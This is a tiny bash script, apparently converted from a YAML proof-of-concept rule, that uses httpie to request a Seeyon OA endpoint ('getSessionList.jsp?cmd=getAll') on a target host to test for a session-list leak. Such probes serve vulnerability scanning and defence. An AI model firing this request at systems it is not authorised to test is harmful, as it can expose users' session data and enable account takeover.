#!/bin/bash
# Converted from pocs\seeyon-session-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/yyoa/ext/https/getSessionList.jsp?cmd=getAll"
